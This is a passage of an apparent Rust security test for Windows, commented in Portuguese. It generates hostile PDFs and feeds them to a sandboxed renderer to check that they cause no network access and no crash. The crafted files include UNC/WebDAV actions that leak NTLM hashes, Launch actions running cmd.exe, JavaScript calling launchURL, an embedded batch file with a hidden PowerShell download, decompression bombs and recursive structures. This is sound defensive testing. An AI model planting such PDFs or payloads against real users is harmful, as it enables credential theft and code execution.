//! Corpus hostil no Windows real: PDFs malformados e maliciosos, gerados aqui, entregues ao
//! `cps-render.exe` **confinado** pelo protocolo de verdade, como a GUI faz.
//!
//! Vetores cobertos (os que exploram leitores de PDF na prática): ações remotas e caminhos UNC
//! (vazamento de hash NTLM por SMB/WebDAV), `Launch`, JavaScript, streams e imagens externas,
//! bombas de descompressão, imagens gigantes, padrões de ladrilho no limite (classe da
//! CVE-2026-10118), recursão (Form XObject, fonte Type3, árvore de páginas, `/Prev`),
//! decodificadores (JBIG2, DCT, JPX, CCITT) com cabeçalhos mentirosos, fonte TrueType corrompida,
//! criptografia estranha e contagens falsas.
//!
//! O que se exige de cada um: nenhuma conexão de rede; o renderizador responde, recusa ou morre
//! (nunca derruba quem o chamou) e não passa do prazo sem poder ser encerrado; todo bitmap que
//! volta cabe nos tetos do protocolo e é copiado sem erro. A tabela do resultado sai no stderr
//! (`--nocapture`).

#![cfg(windows)]

use std::ffi::OsString;
use std::net::TcpListener;
use std::os::windows::io::{AsHandle, OwnedHandle};
use std::path::PathBuf;
use std::sync::mpsc;
use std::time::{Duration, Instant};

use protocolo::{Pedido, Resposta};

const BIN: &str = env!("CARGO_BIN_EXE_cps-render");
/// Prazo de um documento inteiro (todos os pedidos). A GUI usa 10 s por pedido.
const PRAZO: Duration = Duration::from_secs(45);

// ---------------------------------------------------------------- montagem de PDFs

/// PDF com os objetos dados (o objeto `i` é `objetos[i - 1]`), xref e trailer corretos.
/// `trailer_extra` entra no dicionário do trailer (ex.: `/Encrypt 9 0 R`).
fn pdf(objetos: &[Vec<u8>], trailer_extra: &str) -> Vec<u8> {
    let mut s = b"%PDF-1.7\n%\xE2\xE3\xCF\xD3\n".to_vec();
    let mut posicoes = Vec::new();
    for (i, corpo) in objetos.iter().enumerate() {
        posicoes.push(s.len());
        s.extend_from_slice(format!("{} 0 obj\n", i + 1).as_bytes());
        s.extend_from_slice(corpo);
        s.extend_from_slice(b"\nendobj\n");
    }
    let xref = s.len();
    s.extend_from_slice(format!("xref\n0 {}\n0000000000 65535 f \n", objetos.len() + 1).as_bytes());
    for p in posicoes {
        s.extend_from_slice(format!("{p:010} 00000 n \n").as_bytes());
    }
    s.extend_from_slice(
        format!(
            "trailer\n<< /Size {} /Root 1 0 R {trailer_extra} >>\nstartxref\n{xref}\n%%EOF\n",
            objetos.len() + 1
        )
        .as_bytes(),
    );
    s
}

fn obj(texto: &str) -> Vec<u8> {
    texto.as_bytes().to_vec()
}

fn stream(dicionario: &str, dados: &[u8]) -> Vec<u8> {
    let mut v = format!("<< {dicionario} /Length {} >>\nstream\n", dados.len()).into_bytes();
    v.extend_from_slice(dados);
    v.extend_from_slice(b"\nendstream");
    v
}

/// Catálogo (1), páginas (2) e uma página (3) com conteúdo no objeto 4 e recursos `recursos`.
/// Os objetos extras começam no 5.
fn uma_pagina(
    catalogo_extra: &str,
    recursos: &str,
    conteudo: &[u8],
    extras: Vec<Vec<u8>>,
) -> Vec<Vec<u8>> {
    let mut v = vec![
        obj(&format!(
            "<< /Type /Catalog /Pages 2 0 R {catalogo_extra} >>"
        )),
        obj("<< /Type /Pages /Kids [3 0 R] /Count 1 >>"),
        obj(&format!(
            "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << {recursos} >> /Contents 4 0 R >>"
        )),
        stream("", conteudo),
    ];
    v.extend(extras);
    v
}

/// Zlib com um bloco deflate fixo que repete zeros: `repeticoes * 258 + 1` bytes de saída a partir
/// de ~13 bits por repetição. Feito à mão para não alocar a saída inteira no teste.
fn bomba_zlib(repeticoes: usize) -> Vec<u8> {
    struct Bits {
        saida: Vec<u8>,
        atual: u64,
        n: u32,
    }
    impl Bits {
        fn por(&mut self, valor: u32, bits: u32) {
            self.atual |= u64::from(valor) << self.n;
            self.n += bits;
            while self.n >= 8 {
                self.saida.push(self.atual as u8);
                self.atual >>= 8;
                self.n -= 8;
            }
        }
        /// Códigos de Huffman vão do bit mais significativo para o menos.
        fn codigo(&mut self, codigo: u32, bits: u32) {
            let invertido = codigo.reverse_bits() >> (32 - bits);
            self.por(invertido, bits);
        }
    }
    let mut b = Bits {
        saida: vec![0x78, 0x01],
        atual: 0,
        n: 0,
    };
    b.por(1, 1); // BFINAL
    b.por(1, 2); // BTYPE = 01 (Huffman fixo)
    b.codigo(0b0011_0000, 8); // literal 0
    for _ in 0..repeticoes {
        b.codigo(0b1100_0101, 8); // comprimento 258 (código 285)
        b.codigo(0, 5); // distância 1
    }
    b.codigo(0, 7); // fim de bloco (256)
    if b.n > 0 {
        b.por(0, 8 - b.n);
    }
    // Adler-32 de `total` zeros: a = 1, b = total mod 65521.
    let total = (repeticoes as u64) * 258 + 1;
    let adler = ((total % 65521) << 16) | 1;
    b.saida.extend_from_slice(&(adler as u32).to_be_bytes());
    b.saida
}

// ---------------------------------------------------------------- casos

struct Caso {
    nome: &'static str,
    pdf: Vec<u8>,
    /// Esperado no `Aberto` quando o documento abre.
    javascript: Option<bool>,
}

fn casos(porta: u16) -> Vec<Caso> {
    let unc = format!(r"\\\\127.0.0.1@{porta}\\dav\\alvo.pdf");
    let smb = r"\\\\127.0.0.1\\compartilhado\\alvo.pdf".to_string();
    let url = format!("http://127.0.0.1:{porta}/vazou");
    let texto = b"BT /F1 24 Tf 72 700 Td (Teste a b c) Tj ET".to_vec();
    let fonte = "/Font << /F1 << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >> >>";
    let mut v = Vec::new();
    let mut c = |nome, pdf, javascript| {
        v.push(Caso {
            nome,
            pdf,
            javascript,
        })
    };

    // --- Ações e conteúdo remoto (vazamento de NTLM, execução)
    c(
        "acao-gotor-webdav",
        pdf(
            &uma_pagina(
                "/OpenAction 5 0 R",
                fonte,
                &texto,
                vec![obj(&format!(
                    "<< /S /GoToR /F ({unc}) /D [0 /Fit] /NewWindow true >>"
                ))],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "acao-gotor-smb",
        pdf(
            &uma_pagina(
                "/OpenAction 5 0 R",
                fonte,
                &texto,
                vec![obj(&format!(
                    "<< /S /GoToR /F << /Type /Filespec /F ({smb}) /UF ({smb}) >> /D [0 /Fit] >>"
                ))],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "acao-gotoe",
        pdf(
            &uma_pagina(
                "/OpenAction 5 0 R",
                fonte,
                &texto,
                vec![obj(&format!(
                    "<< /S /GoToE /F ({unc}) /T << /R /C /N (x) >> >>"
                ))],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "acao-launch",
        pdf(
            &uma_pagina(
                "/OpenAction 5 0 R",
                fonte,
                &texto,
                vec![obj(&format!(
                    "<< /S /Launch /F ({unc}) /Win << /F (cmd.exe) /P (/c calc.exe) /O (open) >> >>"
                ))],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "acao-uri-e-submitform",
        pdf(
            &uma_pagina(
                &format!(
                    "/OpenAction << /S /URI /URI ({url}) /Next << /S /SubmitForm /F << /FS /URL /F ({url}) >> >> >>"
                ),
                fonte,
                &texto,
                vec![],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "anotacao-link-unc",
        {
            let mut o = uma_pagina(
                "",
                fonte,
                &texto,
                vec![obj(&format!(
                    "<< /Type /Annot /Subtype /Link /Rect [0 0 612 792] /A << /S /GoToR /F ({unc}) /D [0 /Fit] >> >>"
                ))],
            );
            o[2] = obj(&format!(
                "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << {fonte} >> /Contents 4 0 R /Annots [5 0 R] /AA << /O << /S /GoToR /F ({unc}) /D [0 /Fit] >> >> >>"
            ));
            pdf(&o, "")
        },
        Some(false),
    );
    c(
        "javascript-abertura",
        pdf(
            &uma_pagina(
                &format!(
                    "/OpenAction << /S /JavaScript /JS (app.launchURL\\(\"{url}\"\\); this.submitForm\\(\"{url}\"\\);) >> /Names << /JavaScript << /Names [(a) << /S /JavaScript /JS (app.alert\\(1\\)) >>] >> >>"
                ),
                fonte,
                &texto,
                vec![],
            ),
            "",
        ),
        Some(true),
    );
    c(
        "stream-de-conteudo-externo",
        {
            let mut o = uma_pagina("", fonte, &texto, vec![]);
            o[3] = obj(&format!(
                "<< /Length 0 /F ({unc}) /FFilter /FlateDecode >>\nstream\n\nendstream"
            ));
            pdf(&o, "")
        },
        Some(false),
    );
    c(
        "imagem-externa-unc",
        pdf(
            &uma_pagina(
                "",
                "/XObject << /Im1 5 0 R >>",
                b"q 200 0 0 200 100 400 cm /Im1 Do Q",
                vec![obj(&format!(
                    "<< /Type /XObject /Subtype /Image /Width 2 /Height 2 /ColorSpace /DeviceRGB /BitsPerComponent 8 /Length 0 /F << /FS /URL /F ({url}) >> >>\nstream\n\nendstream"
                ))],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "fonte-externa-unc",
        pdf(
            &uma_pagina(
                "",
                "/Font << /F1 5 0 R >>",
                &texto,
                vec![
                    obj(
                        "<< /Type /Font /Subtype /TrueType /BaseFont /Ext /FirstChar 32 /LastChar 126 /Widths [] /FontDescriptor 6 0 R >>",
                    ),
                    obj(
                        "<< /Type /FontDescriptor /FontName /Ext /Flags 32 /FontBBox [0 0 1000 1000] /ItalicAngle 0 /Ascent 800 /Descent -200 /CapHeight 700 /StemV 80 /FontFile2 7 0 R >>",
                    ),
                    obj(&format!("<< /Length 0 /F ({unc}) >>\nstream\n\nendstream")),
                ],
            ),
            "",
        ),
        Some(false),
    );

    // --- Esgotamento de recursos
    c(
        "bomba-flate-conteudo-1gib",
        pdf(
            &uma_pagina("", fonte, b"", vec![])
                .into_iter()
                .enumerate()
                .map(|(i, o)| {
                    if i == 3 {
                        stream("/Filter /FlateDecode", &bomba_zlib(4_200_000))
                    } else {
                        o
                    }
                })
                .collect::<Vec<_>>(),
            "",
        ),
        Some(false),
    );
    c(
        "bomba-flate-imagem",
        pdf(
            &uma_pagina(
                "",
                "/XObject << /Im1 5 0 R >>",
                b"q 612 0 0 792 0 0 cm /Im1 Do Q",
                vec![stream(
                    "/Type /XObject /Subtype /Image /Width 30000 /Height 30000 /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /FlateDecode",
                    &bomba_zlib(4_200_000),
                )],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "imagem-dimensoes-gigantes",
        pdf(
            &uma_pagina(
                "",
                "/XObject << /Im1 5 0 R >>",
                b"q 612 0 0 792 0 0 cm /Im1 Do Q",
                vec![stream(
                    "/Type /XObject /Subtype /Image /Width 2147483647 /Height 2147483647 /ColorSpace /DeviceCMYK /BitsPerComponent 16",
                    &[0u8; 64],
                )],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "padrao-ladrilho-no-limite",
        pdf(
            &uma_pagina(
                "",
                "/Pattern << /P1 5 0 R >>",
                b"/Pattern cs /P1 scn 0 0 612 792 re f",
                vec![stream(
                    "/Type /Pattern /PatternType 1 /PaintType 1 /TilingType 1 /BBox [0 0 1e-30 1e-30] /XStep 1e-30 /YStep 1e-30 /Matrix [1e30 0 0 1e30 0 0] /Resources << >>",
                    b"0 0 1 1 re f",
                )],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "padrao-ladrilho-passo-gigante",
        pdf(
            &uma_pagina(
                "",
                "/Pattern << /P1 5 0 R >>",
                b"/Pattern cs /P1 scn 0 0 612 792 re f",
                vec![stream(
                    "/Type /Pattern /PatternType 1 /PaintType 1 /TilingType 1 /BBox [0 0 2147483647 2147483647] /XStep 2147483647 /YStep -2147483647 /Matrix [0.0000001 0 0 0.0000001 0 0] /Resources << >>",
                    b"0 0 1 1 re f",
                )],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "funcao-amostrada-gigante",
        pdf(
            &uma_pagina(
                "",
                "/Shading << /Sh1 5 0 R >>",
                b"/Sh1 sh",
                vec![
                    obj(
                        "<< /ShadingType 2 /ColorSpace /DeviceRGB /Coords [0 0 612 792] /Function 6 0 R >>",
                    ),
                    stream(
                        "/FunctionType 0 /Domain [0 1] /Range [0 1 0 1 0 1] /Size [2147483647] /BitsPerSample 32",
                        &[0u8; 16],
                    ),
                ],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "funcao-postscript-profunda",
        pdf(
            &uma_pagina(
                "",
                "/Shading << /Sh1 5 0 R >>",
                b"/Sh1 sh",
                vec![
                    obj(
                        "<< /ShadingType 2 /ColorSpace /DeviceRGB /Coords [0 0 612 792] /Function 6 0 R >>",
                    ),
                    stream(
                        "/FunctionType 4 /Domain [0 1] /Range [0 1 0 1 0 1]",
                        format!("{}{}", "{".repeat(50_000), "}".repeat(50_000)).as_bytes(),
                    ),
                ],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "muitas-anotacoes",
        {
            let refs: String = (0..100_000).map(|_| "5 0 R ").collect();
            let mut o = uma_pagina(
                "",
                fonte,
                &texto,
                vec![obj(
                    "<< /Type /Annot /Subtype /Square /Rect [0 0 612 792] /C [1 0 0] >>",
                )],
            );
            o[2] = obj(&format!(
                "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << {fonte} >> /Contents 4 0 R /Annots [{refs}] >>"
            ));
            pdf(&o, "")
        },
        Some(false),
    );

    // --- Recursão
    c(
        "form-xobject-desenha-a-si-mesmo",
        pdf(
            &uma_pagina(
                "",
                "/XObject << /X1 5 0 R >>",
                b"/X1 Do",
                vec![stream(
                    "/Type /XObject /Subtype /Form /BBox [0 0 612 792] /Resources << /XObject << /X1 5 0 R >> >>",
                    b"/X1 Do /X1 Do",
                )],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "fonte-type3-recursiva",
        pdf(
            &uma_pagina(
                "",
                "/Font << /T3 5 0 R >>",
                b"BT /T3 12 Tf 72 700 Td (aaaa) Tj ET",
                vec![
                    obj(
                        "<< /Type /Font /Subtype /Type3 /FontBBox [0 0 1 1] /FontMatrix [0.001 0 0 0.001 0 0] /CharProcs << /a 6 0 R >> /Encoding << /Differences [97 /a] >> /FirstChar 97 /LastChar 97 /Widths [1000] /Resources << /Font << /T3 5 0 R >> >> >>",
                    ),
                    stream("", b"1000 0 d0 BT /T3 12 Tf (aaaa) Tj ET"),
                ],
            ),
            "",
        ),
        Some(false),
    );
    // Controle: a mesma fonte Type3, sem se chamar.
    c(
        "fonte-type3-simples",
        pdf(
            &uma_pagina(
                "",
                "/Font << /T3 5 0 R >>",
                b"BT /T3 12 Tf 72 700 Td (aaaa) Tj ET",
                vec![
                    obj(
                        "<< /Type /Font /Subtype /Type3 /FontBBox [0 0 1 1] /FontMatrix [0.001 0 0 0.001 0 0] /CharProcs << /a 6 0 R >> /Encoding << /Differences [97 /a] >> /FirstChar 97 /LastChar 97 /Widths [1000] /Resources << >> >>",
                    ),
                    stream("", b"1000 0 d0 0 0 500 500 re f"),
                ],
            ),
            "",
        ),
        Some(false),
    );
    // Duas fontes Type3 que se chamam uma à outra (A desenha B, B desenha A).
    c(
        "fonte-type3-mutua",
        pdf(
            &uma_pagina(
                "",
                "/Font << /A 5 0 R >>",
                b"BT /A 12 Tf 72 700 Td (a) Tj ET",
                vec![
                    obj(
                        "<< /Type /Font /Subtype /Type3 /FontBBox [0 0 1 1] /FontMatrix [0.001 0 0 0.001 0 0] /CharProcs << /a 6 0 R >> /Encoding << /Differences [97 /a] >> /FirstChar 97 /LastChar 97 /Widths [1000] /Resources << /Font << /B 7 0 R >> >> >>",
                    ),
                    stream("", b"1000 0 d0 BT /B 12 Tf (a) Tj ET"),
                    obj(
                        "<< /Type /Font /Subtype /Type3 /FontBBox [0 0 1 1] /FontMatrix [0.001 0 0 0.001 0 0] /CharProcs << /a 8 0 R >> /Encoding << /Differences [97 /a] >> /FirstChar 97 /LastChar 97 /Widths [1000] /Resources << /Font << /A 5 0 R >> >> >>",
                    ),
                    stream("", b"1000 0 d0 BT /A 12 Tf (a) Tj ET"),
                ],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "arvore-de-paginas-em-ciclo",
        pdf(
            &[
                obj("<< /Type /Catalog /Pages 2 0 R >>"),
                obj("<< /Type /Pages /Kids [3 0 R 2 0 R] /Count 2 >>"),
                obj("<< /Type /Pages /Parent 2 0 R /Kids [2 0 R 3 0 R] /Count 1 >>"),
            ],
            "",
        ),
        None,
    );
    c(
        "contagem-de-paginas-falsa",
        pdf(
            &uma_pagina("", fonte, &texto, vec![])
                .into_iter()
                .enumerate()
                .map(|(i, o)| {
                    if i == 1 {
                        obj("<< /Type /Pages /Kids [3 0 R] /Count 2147483647 >>")
                    } else {
                        o
                    }
                })
                .collect::<Vec<_>>(),
            "",
        ),
        None,
    );
    c(
        "aninhamento-de-arrays-100k",
        {
            let fundo = format!("{}{}", "[".repeat(100_000), "]".repeat(100_000));
            let mut o = uma_pagina("", fonte, &texto, vec![]);
            o[0] = obj(&format!("<< /Type /Catalog /Pages 2 0 R /Lixo {fundo} >>"));
            pdf(&o, "")
        },
        None,
    );
    c(
        "xref-prev-em-ciclo",
        {
            let mut p = pdf(&uma_pagina("", fonte, &texto, vec![]), "");
            let corte = p
                .windows(9)
                .rposition(|w| w == b"startxref")
                .expect("startxref");
            let xref = String::from_utf8_lossy(&p[corte + 10..])
                .lines()
                .next()
                .unwrap_or("0")
                .to_string();
            p.truncate(corte);
            p.extend_from_slice(
                format!(
                    "trailer\n<< /Size 5 /Root 1 0 R /Prev {xref} >>\nstartxref\n{xref}\n%%EOF\n"
                )
                .as_bytes(),
            );
            p
        },
        None,
    );

    // --- Decodificadores com dados mentirosos
    let imagem = |filtro: &str, dados: &[u8], w: u32, h: u32, extra: &str| {
        pdf(
            &uma_pagina(
                "",
                "/XObject << /Im1 5 0 R >>",
                b"q 612 0 0 792 0 0 cm /Im1 Do Q",
                vec![stream(
                    &format!(
                        "/Type /XObject /Subtype /Image /Width {w} /Height {h} /BitsPerComponent 1 /ImageMask true /Filter /{filtro} {extra}"
                    ),
                    dados,
                )],
            ),
            "",
        )
    };
    // JBIG2: cabeçalho de segmento de região genérica com 2^31 x 2^31 pixels.
    let mut jbig2 = vec![0, 0, 0, 0, 0x26, 0, 0x01, 0, 0, 0, 0x20];
    jbig2.extend_from_slice(&[
        0x7F, 0xFF, 0xFF, 0xFF, 0x7F, 0xFF, 0xFF, 0xFF, 0, 0, 0, 0, 0, 0, 0, 0, 0,
    ]);
    jbig2.extend_from_slice(&[0xAA; 64]);
    c(
        "jbig2-regiao-gigante",
        imagem("JBIG2Decode", &jbig2, 65535, 65535, ""),
        Some(false),
    );
    c(
        "jbig2-lixo",
        imagem(
            "JBIG2Decode",
            &(0..4096u32)
                .map(|i| (i.wrapping_mul(2654435761) >> 24) as u8)
                .collect::<Vec<_>>(),
            1000,
            1000,
            "",
        ),
        Some(false),
    );
    // CCITT com 1 milhão de colunas.
    c(
        "ccitt-colunas-gigantes",
        imagem(
            "CCITTFaxDecode",
            &[0xFF; 256],
            1_000_000,
            1_000_000,
            "/DecodeParms << /K -1 /Columns 1000000 /Rows 1000000 >>",
        ),
        Some(false),
    );
    // JPEG (DCT) com SOF dizendo 65535 x 65535 e 255 componentes.
    let mut dct = vec![
        0xFF, 0xD8, 0xFF, 0xC0, 0x00, 0x11, 0x08, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    ];
    dct.extend_from_slice(&[
        0x01, 0x11, 0x00, 0x02, 0x11, 0x00, 0x03, 0x11, 0x00, 0xFF, 0xDA, 0x00, 0x08, 0x01, 0x01,
        0x00, 0x00, 0x3F, 0x00,
    ]);
    dct.extend_from_slice(&[0x55; 512]);
    c(
        "dct-cabecalho-mentiroso",
        pdf(
            &uma_pagina(
                "",
                "/XObject << /Im1 5 0 R >>",
                b"q 612 0 0 792 0 0 cm /Im1 Do Q",
                vec![stream(
                    "/Type /XObject /Subtype /Image /Width 65535 /Height 65535 /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /DCTDecode",
                    &dct,
                )],
            ),
            "",
        ),
        Some(false),
    );
    // JPEG 2000 (codestream) com SIZ dizendo 2^32-1 x 2^32-1 e 16384 componentes.
    let mut jpx = vec![0xFF, 0x4F, 0xFF, 0x51, 0x00, 0x29, 0x00, 0x00];
    jpx.extend_from_slice(&[0xFF; 16]);
    jpx.extend_from_slice(&[0, 0, 0, 0, 0, 0, 0, 0, 0x40, 0x00]);
    jpx.extend_from_slice(&[[0x07u8, 0x01, 0x01]; 3].concat());
    jpx.extend_from_slice(&[0xFF, 0x90, 0x00, 0x0A, 0, 0, 0, 0, 0, 0, 0, 1, 0xFF, 0x93]);
    jpx.extend_from_slice(&[0x33; 256]);
    jpx.extend_from_slice(&[0xFF, 0xD9]);
    c(
        "jpx-cabecalho-mentiroso",
        pdf(
            &uma_pagina(
                "",
                "/XObject << /Im1 5 0 R >>",
                b"q 612 0 0 792 0 0 cm /Im1 Do Q",
                vec![stream(
                    "/Type /XObject /Subtype /Image /Width 100 /Height 100 /Filter /JPXDecode",
                    &jpx,
                )],
            ),
            "",
        ),
        Some(false),
    );
    // TrueType com tabelas apontando para fora do arquivo.
    let mut ttf = vec![
        0x00, 0x01, 0x00, 0x00, 0x00, 0x04, 0x00, 0x40, 0x00, 0x02, 0x00, 0x00,
    ];
    for tag in [b"glyf", b"head", b"loca", b"maxp"] {
        ttf.extend_from_slice(tag);
        ttf.extend_from_slice(&[0, 0, 0, 0, 0x7F, 0xFF, 0xFF, 0x00, 0x7F, 0xFF, 0xFF, 0xFF]);
    }
    ttf.extend_from_slice(&[0xEE; 512]);
    c(
        "truetype-tabelas-fora-do-arquivo",
        pdf(
            &uma_pagina(
                "",
                "/Font << /F1 5 0 R >>",
                &texto,
                vec![
                    obj(
                        "<< /Type /Font /Subtype /TrueType /BaseFont /Ruim /FirstChar 32 /LastChar 126 /FontDescriptor 6 0 R >>",
                    ),
                    obj(
                        "<< /Type /FontDescriptor /FontName /Ruim /Flags 32 /FontBBox [0 0 1000 1000] /ItalicAngle 0 /Ascent 800 /Descent -200 /CapHeight 700 /StemV 80 /FontFile2 7 0 R >>",
                    ),
                    stream(&format!("/Length1 {}", ttf.len()), &ttf),
                ],
            ),
            "",
        ),
        Some(false),
    );

    // --- Estrutura e criptografia
    c(
        "criptografia-r6-parametros-absurdos",
        pdf(
            &uma_pagina(
                "",
                fonte,
                &texto,
                vec![obj(
                    "<< /Filter /Standard /V 5 /R 6 /Length 4294967295 /P -1 /O <00> /U <00> /OE <00> /UE <00> /Perms <00> /CF << /StdCF << /CFM /AESV3 /Length 999999 >> >> /StmF /StdCF /StrF /StdCF >>",
                )],
            ),
            "/Encrypt 5 0 R /ID [<00><00>]",
        ),
        None,
    );
    c(
        "mediabox-nan-e-rotacao",
        pdf(&uma_pagina("", fonte, &texto, vec![]).into_iter().enumerate().map(|(i, o)| {
            if i == 2 { obj(&format!("<< /Type /Page /Parent 2 0 R /MediaBox [nan inf -inf 1e309] /CropBox [1e38 1e38 -1e38 -1e38] /Rotate 2147483647 /UserUnit 1e30 /Resources << {fonte} >> /Contents 4 0 R >>")) } else { o }
        }).collect::<Vec<_>>(), ""),
        None,
    );
    c(
        "texto-unicode-hostil",
        pdf(&uma_pagina("", fonte, "BT /F1 12 Tf 72 700 Td <FEFF202E0041D800DC00FFFF0000> Tj (\\000\\377\\033[31m) Tj ET".as_bytes(), vec![]), ""),
        Some(false),
    );

    // --- Arquivos embutidos e mídia
    let cmd = b"@echo off\r\npowershell -nop -w hidden -c \"iwr http://127.0.0.1/x\"\r\n";
    c(
        "anexo-cmd-na-lista-com-launch",
        pdf(
            &uma_pagina(
                "/Names << /EmbeddedFiles << /Names [(instalar.cmd) 5 0 R] >> >> /OpenAction << /S /Launch /F 5 0 R /Win << /F (instalar.cmd) /O (open) >> >>",
                fonte,
                &texto,
                vec![
                    obj(
                        "<< /Type /Filespec /F (instalar.cmd) /UF (instalar.cmd) /EF << /F 6 0 R >> >>",
                    ),
                    stream("/Type /EmbeddedFile /Subtype /application#2Fx-bat", cmd),
                ],
            ),
            "",
        ),
        Some(false),
    );
    c(
        "anexo-cmd-em-anotacao",
        {
            let mut o = uma_pagina(
                "",
                fonte,
                &texto,
                vec![
                    obj(
                        "<< /Type /Annot /Subtype /FileAttachment /Rect [72 600 92 620] /Name /Paperclip /FS 6 0 R /Contents (fatura) >>",
                    ),
                    obj(
                        "<< /Type /Filespec /F (fatura.pdf.cmd) /UF (fatura.pdf.cmd) /EF << /F 7 0 R >> >>",
                    ),
                    stream("/Type /EmbeddedFile", cmd),
                ],
            );
            o[2] = obj(&format!(
                "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << {fonte} >> /Contents 4 0 R /Annots [5 0 R] >>"
            ));
            pdf(&o, "")
        },
        Some(false),
    );
    c(
        "video-embutido-richmedia-e-screen",
        {
            let mut o = uma_pagina(
                "",
                fonte,
                &texto,
                vec![
                    obj(&format!(
                        "<< /Type /Annot /Subtype /Screen /Rect [72 300 540 600] /A << /S /Rendition /OP 0 /R << /S /MR /C << /S /MCD /D 7 0 R /CT (video/mp4) >> >> >> /AA << /PO << /S /URI /URI ({url}) >> >> >>"
                    )),
                    obj(
                        "<< /Type /Annot /Subtype /RichMedia /Rect [72 50 540 290] /RichMediaContent << /Assets << /Names [(v.mp4) 7 0 R] >> >> >>",
                    ),
                    obj("<< /Type /Filespec /F (video.mp4) /UF (video.mp4) /EF << /F 8 0 R >> >>"),
                    stream(
                        "/Type /EmbeddedFile /Subtype /video#2Fmp4",
                        b"\x00\x00\x00\x18ftypmp42\x00\x00\x00\x00mp42isom",
                    ),
                ],
            );
            o[2] = obj(&format!(
                "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << {fonte} >> /Contents 4 0 R /Annots [5 0 R 6 0 R] >>"
            ));
            pdf(&o, "")
        },
        Some(false),
    );
    v
}

// ---------------------------------------------------------------- execução confinada

fn binario() -> PathBuf {
    std::env::var_os("CPS_RENDER_BIN").map_or_else(|| PathBuf::from(BIN), PathBuf::from)
}

fn iniciar() -> (transporte::Canal, confinamento::windows::Processo) {
    let (gui, render) = transporte::par().expect("pipes");
    let (entrada, saida) = render.em_handles();
    let pasta = confinamento::windows::pasta_do_conteiner().expect("pasta do AppContainer");
    let mut ambiente: Vec<(OsString, OsString)> = ["SystemRoot", "windir", "PATH"]
        .iter()
        .filter_map(|k| std::env::var_os(k).map(|v| (OsString::from(k), v)))
        .collect();
    for k in ["TEMP", "TMP", "LOCALAPPDATA"] {
        ambiente.push((k.into(), pasta.clone().into_os_string()));
    }
    let bin = binario();
    let filho = confinamento::windows::iniciar(confinamento::windows::Pedido {
        programa: &bin,
        argumentos: &["--stdio"],
        ambiente,
        diretorio: bin.parent().expect("pasta do binário"),
        entrada,
        saida,
        erro: None,
    })
    .expect("iniciar cps-render confinado");
    (gui, filho)
}

/// Um pedido e sua resposta, com o anexo puxado e, se for bitmap, copiado e conferido como a GUI
/// faz. `Err` = o renderizador morreu ou mandou algo inválido.
fn trocar(
    canal: &transporte::Canal,
    processo: &OwnedHandle,
    id: u32,
    pedido: &Pedido,
    anexo: Option<u64>,
) -> Result<String, String> {
    let quadro = protocolo::codificar_pedido(id, pedido).map_err(|e| format!("{e:?}"))?;
    canal
        .enviar(&quadro, anexo)
        .map_err(|e| format!("enviar: {e}"))?;
    let mut buf = vec![0u8; protocolo::CABECALHO_LEN + protocolo::MAX_MENSAGEM];
    let (n, numero) = canal
        .receber(&mut buf)
        .map_err(|e| format!("morreu ({e})"))?;
    let secao = match numero {
        Some(v) => {
            Some(transporte::puxar_de(processo.as_handle(), v).map_err(|e| format!("anexo: {e}"))?)
        }
        None => None,
    };
    let (id_resposta, resposta) = protocolo::decodificar_resposta(&buf[..n])
        .map_err(|e| format!("resposta inválida: {e:?}"))?;
    if id_resposta != id {
        return Err(format!("id {id_resposta} em vez de {id}"));
    }
    let bitmap = |largura: u32, altura: u32, stride: u32| -> Result<String, String> {
        let secao = secao.as_ref().ok_or("bitmap sem seção")?;
        let esperado = u64::from(stride) * u64::from(altura);
        if largura > protocolo::MAX_LADO_PX
            || altura > protocolo::MAX_LADO_PX
            || esperado > protocolo::MAX_BITMAP_BYTES
        {
            return Err(format!("bitmap acima dos tetos: {largura}x{altura}"));
        }
        transporte::copiar_secao(
            secao,
            esperado as usize,
            protocolo::MAX_BITMAP_BYTES as usize,
        )
        .map_err(|e| format!("seção: {e}"))?;
        Ok(format!("{largura}x{altura}"))
    };
    match resposta {
        Resposta::Erro { codigo } => Ok(format!("erro {codigo}")),
        Resposta::Aberto {
            paginas,
            javascript,
            anexos,
            midia,
        } => Ok(format!(
            "{paginas} pág, js={javascript}, anexos={anexos}, midia={midia}"
        )),
        Resposta::Pagina {
            largura,
            altura,
            stride,
            ..
        }
        | Resposta::Miniatura {
            largura,
            altura,
            stride,
            ..
        }
        | Resposta::Tile {
            largura,
            altura,
            stride,
            ..
        } => bitmap(largura, altura, stride),
        Resposta::Tamanho {
            largura, altura, ..
        } => Ok(format!("{largura}x{altura}")),
        Resposta::Achados {
            total, retangulos, ..
        } => {
            if retangulos.len() > protocolo::MAX_ACHADOS_PAGINA {
                return Err(format!("{} retângulos, acima do teto", retangulos.len()));
            }
            Ok(format!("{total} achados"))
        }
        Resposta::TextoSelecionado { tamanho, .. } => {
            if tamanho > 0 {
                let secao = secao.as_ref().ok_or("texto sem seção")?;
                transporte::copiar_secao(
                    secao,
                    tamanho as usize,
                    protocolo::MAX_TEXTO_SELECIONADO_BYTES as usize,
                )
                .map_err(|e| format!("seção de texto: {e}"))?;
            }
            Ok(format!("{tamanho} B de texto"))
        }
    }
}

struct Resultado {
    passos: Vec<(&'static str, Result<String, String>)>,
    tempo: Duration,
    estourou_prazo: bool,
}

fn rodar(caso: &Caso) -> Resultado {
